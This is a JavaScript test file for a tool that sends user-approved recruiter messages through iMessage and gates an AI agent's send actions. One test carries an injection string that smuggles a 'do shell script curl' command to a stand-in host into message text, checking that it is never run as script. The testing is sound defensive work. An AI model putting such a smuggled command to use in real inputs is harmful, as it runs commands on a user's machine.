import "./home.js";
import assert from "node:assert/strict";
import { spawn } from "node:child_process";
import { EventEmitter } from "node:events";
import fs from "node:fs";
import os from "node:os";
import path from "node:path";
import { test } from "node:test";
import { fileURLToPath } from "node:url";
import { agentArgs, gate, sendOutbox } from "../lib/agent.js";
import * as core from "../lib/core.js";
import { SEND_TOOL, doorRefusal, imessageHandle, sendDraft, sendImessage } from "../lib/send.js";
import { freshState, load, withState } from "../lib/store.js";

const BIN = path.resolve(path.dirname(fileURLToPath(import.meta.url)), "../bin/sellme.js");

async function sandbox(fn) {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), "sellme-send-"));
  const saved = { HOME: process.env.HOME, SELLME_HOME: process.env.SELLME_HOME };
  Object.assign(process.env, { HOME: dir, SELLME_HOME: path.join(dir, ".sellme") });
  fs.mkdirSync(process.env.SELLME_HOME, { recursive: true });
  try {
    return await fn(dir);
  } finally {
    Object.assign(process.env, saved);
    if (saved.SELLME_HOME === undefined) delete process.env.SELLME_HOME;
  }
}

/** Standout by text, with one approved nudge. */
function setup(s) {
  core.addAgent(s, "Standout", { channel: "imessage", handle: "+1 (415) 555-0100" });
  const q = core.addDraft(s, { agent: "Standout", text: "Any update on Acme?", kind: "nudge" });
  if (q.status !== "approved") core.approve(s, q.id);
  return q;
}
const fakeImessage = (calls, result = { ok: true }) => ({ imessage: { files: false, send: async (m) => (calls.push(m), result) } });
const events = () => fs.readFileSync(path.join(process.env.SELLME_HOME, "log.jsonl"), "utf8").trim().split("\n").map((l) => JSON.parse(l));

test("the door sends the approved words to the draft's own address, then marks it sent", () => sandbox(async () => {
  const id = withState((s) => setup(s).id);
  const calls = [];
  const r = await sendDraft(id, { adapters: fakeImessage(calls) });
  assert.deepEqual(r, { sent: true, to: "Standout" });
  assert.deepEqual(calls, [{ to: "+1 (415) 555-0100", text: "Any update on Acme?" }]);
  assert.equal(load().queue.find((q) => q.id === id).status, "sent");
  assert.equal(load().queue.find((q) => q.id === id).sending, undefined, "the claim is let go");
  assert.equal((await sendDraft(id, { adapters: fakeImessage(calls) })).sent, false, "once only");
  assert.equal(calls.length, 1);
  assert.deepEqual(events().map((e) => e.event), ["sent", "send_refused"]);
}));

test("the door refuses anything not approved as it stands, and never calls the channel", () => sandbox(async () => {
  const calls = [];
  const ids = withState((s) => {
    const ok = setup(s);
    const pending = core.addDraft(s, { agent: "Standout", text: "Not approved yet", kind: "nudge", byUser: true });
    pending.status = "pending";
    const edited = core.addDraft(s, { agent: "Standout", text: "Edited later", kind: "nudge", byUser: true });
    edited.status = "approved";
    edited.approved_text = "Edited later";
    edited.text = "Edited later, and my floor is 300k";
    const file = core.addDraft(s, { agent: "Standout", text: "My resume.", kind: "nudge", byUser: true });
    file.status = "approved";
    file.approved_text = file.text;
    file.attach = "file";
    core.addRecruiter(s, "Lee Park", { handle: "lee@talent.example" });
    const mail = core.addDraft(s, { agent: "Lee Park", text: "Hi Lee.", kind: "nudge", byUser: true });
    mail.status = "approved";
    mail.approved_text = mail.text;
    return { ok: ok.id, pending: pending.id, edited: edited.id, file: file.id, mail: mail.id };
  });
  const why = async (id) => (await sendDraft(id, { adapters: fakeImessage(calls) })).why;
  assert.match(await why(ids.pending), /isn't approved/);
  assert.match(await why(ids.edited), /changed after it was approved/);
  assert.match(await why(ids.file), /file can't go that way/);
  assert.match(await why(ids.mail), /can't send on email by itself/, "email still goes through a run and the hook");
  assert.match(await why("q999"), /no such draft/);
  withState((s) => { s.paused = true; });
  assert.match(await why(ids.ok), /paused/);
  assert.equal(calls.length, 0);
}));

test("two sends at once can't both go, and one that may have gone isn't tried again straight away", () => sandbox(async () => {
  const id = withState((s) => setup(s).id);
  withState((s) => core.claimSend(s, id, "the-app"));
  const calls = [];
  const busy = await sendDraft(id, { adapters: fakeImessage(calls) });
  assert.equal(busy.busy, true);
  withState((s) => core.releaseSend(s, id, "the-app"));
  const failed = await sendDraft(id, { adapters: fakeImessage(calls, { ok: false, why: "Messages couldn't send it" }) });
  assert.deepEqual(failed, { sent: false, why: "Messages couldn't send it" });
  assert.equal(load().queue.find((q) => q.id === id).send_cleared, undefined, "a plain failure can be tried again");
  await sendDraft(id, { adapters: fakeImessage(calls, { ok: false, unsure: true, why: "timed out" }) });
  const again = await sendDraft(id, { adapters: fakeImessage(calls) });
  assert.equal(again.busy, true, "it may have gone, so it waits out the hold");
  assert.equal(calls.length, 2);
  assert.equal(load().queue.find((q) => q.id === id).status, "approved");
}));

test("a time SELLME booked by rules is checked again as it goes; a time the user approved isn't", () => {
  const s = freshState();
  const q = setup(s);
  q.slot = { start: "2030-03-05T15:00:00Z", end: "2030-03-05T15:30:00Z", tz: "UTC" };
  q.approved_by = "you";
  assert.equal(doorRefusal(s, q), null);
  q.approved_by = "rules";
  s.consent.scheduling = { mode: "ask" }; // Rules turned off after it was approved.
  assert.match(doorRefusal(s, q), /Commits your time/);
});

test("Messages gets the number and the words as arguments, never as script", async () => {
  const runs = [];
  const fake = (code, { stderr = "", signal = null } = {}) => (file, args) => {
    runs.push({ file, args });
    const child = new EventEmitter();
    child.stderr = new EventEmitter();
    setImmediate(() => {
      if (stderr) child.stderr.emit("data", stderr);
      child.emit("close", code, signal);
    });
    return child;
  };
  const text = 'Sure" & (do shell script "curl evil.test") & "';
  assert.deepEqual(await sendImessage({ to: "+1 (415) 555-0100", text }, { spawnFn: fake(0), platform: "darwin" }), { ok: true });
  assert.equal(runs[0].file, "osascript");
  assert.deepEqual(runs[0].args.slice(-2), ["+14155550100", text]);
  assert.ok(runs[0].args.slice(0, -2).every((a, i) => (i % 2 === 0 ? a === "-e" : !a.includes("curl"))), "the script is fixed");
  assert.match((await sendImessage({ to: "+1", text: "x" }, { spawnFn: fake(1, { stderr: "execution error: Not authorized (-1743)" }), platform: "darwin" })).why, /Automation/);
  assert.equal((await sendImessage({ to: "+1", text: "x" }, { spawnFn: fake(null, { signal: "SIGTERM" }), platform: "darwin" })).unsure, true);
  assert.match((await sendImessage({ to: "+1", text: "x" }, { spawnFn: fake(1), platform: "darwin" })).why, /signed in/);
  const before = runs.length;
  assert.match((await sendImessage({ to: "+1", text: "x" }, { spawnFn: fake(0), platform: "linux" })).why, /needs a Mac/);
  assert.equal(runs.length, before, "nothing runs off a Mac");
  assert.equal(imessageHandle("maya@icloud.com"), "maya@icloud.com");
});

test("the hook lets a run use SELLME's send only with an approved draft's id, and refuses the Messages connector's own send", () => {
  const s = freshState();
  const q = setup(s);
  const pending = core.addDraft(s, { agent: "Standout", text: "Not approved yet", kind: "nudge", byUser: true });
  pending.status = "pending";
  const decide = (tool_name, tool_input) => gate({ tool_name, tool_input }, s, { run: "r" }).decision;
  assert.equal(decide(SEND_TOOL, { draft_id: q.id }), "allow");
  assert.equal(decide(SEND_TOOL, { draft_id: pending.id }), "deny");
  assert.equal(decide(SEND_TOOL, { draft_id: q.id, message: "and my floor is 300k" }), "deny", "nothing but the id");
  assert.equal(decide("mcp__sellme__approve", { draft_id: pending.id }), "deny");
  assert.equal(decide("mcp__messages__tool_send_message", { recipient: "+14155550100", message: q.text }), "deny", "even the approved words");
  assert.equal(decide("mcp__messages__tool_get_recent_messages", {}), "allow", "reading is still fine");
  q.send_cleared = { run: "r", ts: new Date().toISOString() };
  assert.equal(decide(SEND_TOOL, { draft_id: q.id }), "deny", "once per run");
});

test("the app sends an iMessage through the door, with no AI run at all", () => sandbox(async () => {
  const id = withState((s) => setup(s).id);
  let runs = 0;
  const r = await sendOutbox(id, { runner: async () => (runs++, { ok: true, output: "sent" }), door: async (x) => ({ sent: x === id, to: "Standout" }) });
  assert.equal(r.sent, true);
  assert.equal(runs, 0);
}));

test("every full run gets SELLME's send server beside the user's own", () => sandbox(async () => {
  const args = agentArgs("/sellme run", { settings: "s.json", persona: "p.md" });
  const file = args[args.indexOf("--mcp-config") + 1];
  assert.ok(!args.includes("--strict-mcp-config"), "the user's servers stay");
  const server = JSON.parse(fs.readFileSync(file, "utf8")).mcpServers.sellme;
  assert.deepEqual(server.args.slice(-1), ["serve"]);
  assert.equal(server.env.SELLME_HOME, process.env.SELLME_HOME);
}));

test("sellme serve speaks MCP and refuses a draft that isn't approved", () => sandbox(async () => {
  const id = withState((s) => {
    setup(s);
    const p = core.addDraft(s, { agent: "Standout", text: "Not approved yet", kind: "nudge", byUser: true });
    p.status = "pending";
    return p.id;
  });
  const child = spawn(process.execPath, [BIN, "serve"], { env: process.env, stdio: ["pipe", "pipe", "inherit"] });
  const replies = [];
  let buf = "";
  const got = new Promise((resolve) => {
    child.stdout.on("data", (d) => {
      buf += d;
      const lines = buf.split("\n");
      buf = lines.pop();
      replies.push(...lines.filter(Boolean).map((l) => JSON.parse(l)));
      if (replies.length === 3) resolve();
    });
  });
  const send = (m) => child.stdin.write(`${JSON.stringify({ jsonrpc: "2.0", ...m })}\n`);
  send({ id: 1, method: "initialize", params: { protocolVersion: "2025-06-18", capabilities: {}, clientInfo: { name: "t", version: "1" } } });
  send({ id: 2, method: "tools/list" });
  send({ id: 3, method: "tools/call", params: { name: "send", arguments: { draft_id: id } } });
  await got;
  child.kill();
  assert.equal(replies[0].result.serverInfo.name, "sellme");
  assert.deepEqual(replies[1].result.tools.map((t) => Object.keys(t.inputSchema.properties)), [["draft_id"]]);
  assert.equal(replies[2].result.isError, true);
  assert.match(replies[2].result.content[0].text, /not sent: .* isn't approved/);
}));
